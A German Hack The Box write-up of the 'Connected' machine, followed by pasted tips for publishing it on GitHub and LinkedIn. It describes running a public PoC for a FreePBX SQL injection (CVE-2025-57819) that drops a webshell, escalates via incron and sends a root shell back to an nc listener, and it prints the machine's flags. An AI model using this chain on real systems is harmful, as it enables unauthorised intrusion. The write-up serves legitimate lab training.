## 🎯 Übersicht
- **Maschine:** Connected
- **Betriebssystem:** Sangoma Linux (CentOS 7 basiert)
- **Schwierigkeitsgrad:** Easy/Medium
- **Schwachstelle:** CVE-2025-57819 (Unauthenticated SQL Injection in FreePBX)
- **Ergebnis:** Vollständiger Root-Zugriff (User & Root Flags erbeutet)

## 🔍 1. Reconnaissance (Aufklärung)
Zuerst wurde die Ziel-IP (`10.129.232.175`) mit Nmap gescannt:

```bash
nmap -sCV 10.129.232.175
```
Ergebnis:

Port 22 (SSH): OpenSSH 7.4

Port 80/443 (HTTP/HTTPS): Apache httpd 2.4.6 (CentOS) mit PHP 7.4.16

Der Webserver leitete auf connected.htb weiter. Dies wurde in der /etc/hosts-Datei eingetragen.


Die Analyse der Webanwendung zeigte, dass es sich um eine FreePBX-Instanz handelt.


💥 2. Ausnutzung der Schwachstelle (Exploitation)

Die Maschine war anfällig für CVE-2025-57819, einer unauthentifizierten SQL-Injection im checkPasswordReminder-Endpunkt (/admin/ajax.php?module=userman&command=checkPasswordReminder).

Anstatt die SQL-Injection manuell auszunutzen, wurde ein öffentlicher Proof-of-Concept (PoC) verwendet, der die gesamte Angriffskette automatisiert:

SQL-Injection: Erstellt einen neuen Admin-Benutzer oder injiziert einen Cronjob.

Cronjob: Legt eine PHP-Webshell im Web-Verzeichnis ab.

Webshell: Führt Befehle als Benutzer asterisk aus.

Privilegieneskalation: Nutzt incron (Dateiüberwachung), um ein Skript als root auszuführen.


🛠️ Vorbereitung des Exploits

Da das System keine systemweiten pip-Installationen erlaubte, wurde eine virtuelle Python-Umgebung erstellt:
   
    ```bash
    python3 -m venv venv
    source venv/bin/activate
    pip install requests urllib3
    ```

🚀 Ausführung

Das Exploit-Skript wurde mit der Ziel-URL, der eigenen IP (tun0) und dem Listener-Port ausgeführt:
    
    ```bash
    python3 CVE-2025-57819.py connected.htb 10.10.16.96 4444

Gleichzeitig lauschte ein Netcat-Listener auf Port 4444:

    ```bash
    nc -lvnp 4444


Der Exploit führte die SQL-Injection erfolgreich durch, platzierte die Webshell und triggerte den Incron-Job. Innerhalb weniger Sekunden kam die Root-Shell auf dem Listener an.


🏁 3. Flags

Nach dem Erhalt der Root-Shell wurden die Flags ausgelesen:

User Flag: 9edbce19b54df5e6b5cbc88765ccadaa

Root Flag: 4e5a680e68c239b5198a1fa5826c0328


🧹 4. Aufräumen

Die während des Angriffs erstellte Webshell (shell.php) wurde manuell entfernt, um keine Spuren zu hinterlassen.
📝 Fazit

Die Maschine "Connected" demonstriert die Gefahr von ungepatchten Webanwendungen (FreePBX) und der Verkettung von Schwachstellen (SQLi -> RCE -> Root). Die Nutzung von incron für die Privilegieneskalation ist ein klassisches Szenario in Linux-Umgebungen, die Dateiüberwachungssysteme einsetzen.

Tools: Nmap, Git, Python (venv), Netcat, Curl.


### 💾 Schritt 3: Speichern (Commit)
Scrolle nach unten auf der Seite. 
1. Unter "Commit changes" kannst du eine Nachricht eingeben, z.B. `Initial commit: Connected HTB Writeup`.
2. Klicke auf den grünen Button **"Commit changes"**.

    ```bash
    ### 🖼️ Schritt 4 (Optional): Screenshots hinzufügen
    Deine anderen Repos (wie Unclaimed) haben oft Bilder. Wenn du deine Terminal-Screenshots (Exploit-Erfolg und Root-Shell) im       Repository haben willst:
    1. Klicke im Repository auf **"Add file"** -> **"Upload files"**.
    2. Lade deine Bilder hoch (z.B. `exploit.png` und `shell.png`).
    3. Gehe zurück zur `README.md`, klicke auf Bearbeiten und füge ganz unten folgenden Code ein:
    ```markdown
    ## 📸 Screenshots
    ![SQLi Confirmed](exploit.png)
    ![Root Shell](shell.png)


💼 Schritt 5: Der LinkedIn-Post

Wenn das Repository fertig ist, kopiere den Link (z.B. https://github.com/timqad794/Connected-HTB-Writeup) und poste ihn auf LinkedIn. Hier ist der Text:

🚀 Just pwned the "Connected" box on Hack The Box! 🚀

Today I successfully completed the "Connected" machine. This was a great exercise in full-chain exploitation, combining web vulnerabilities with Linux privilege escalation.

The Attack Path:
    1️⃣ Recon: Nmap revealed a FreePBX instance running on Apache/CentOS.
    2️⃣ Exploit (CVE-2025-57819): Chained an Unauthenticated SQL Injection to drop a webshell and achieve RCE as the asterisk user.
    3️⃣ PrivEsc: Leveraged an incron misconfiguration to trigger a payload as root.
    4️⃣ Flags: Captured both User and Root flags! 🚩

Key Takeaway: Always patch third-party web applications like FreePBX. A simple SQLi can quickly escalate to a full system compromise if file system permissions and cron/incron jobs are not properly secured.

I've documented the entire step-by-step solution in my GitHub repository. Check it out here: [Link einfügen]

#HackTheBox #CyberSecurity #PenetrationTesting #CVE202557819 #FreePBX #InfoSec #RedTeam #LinuxPrivEsc









    
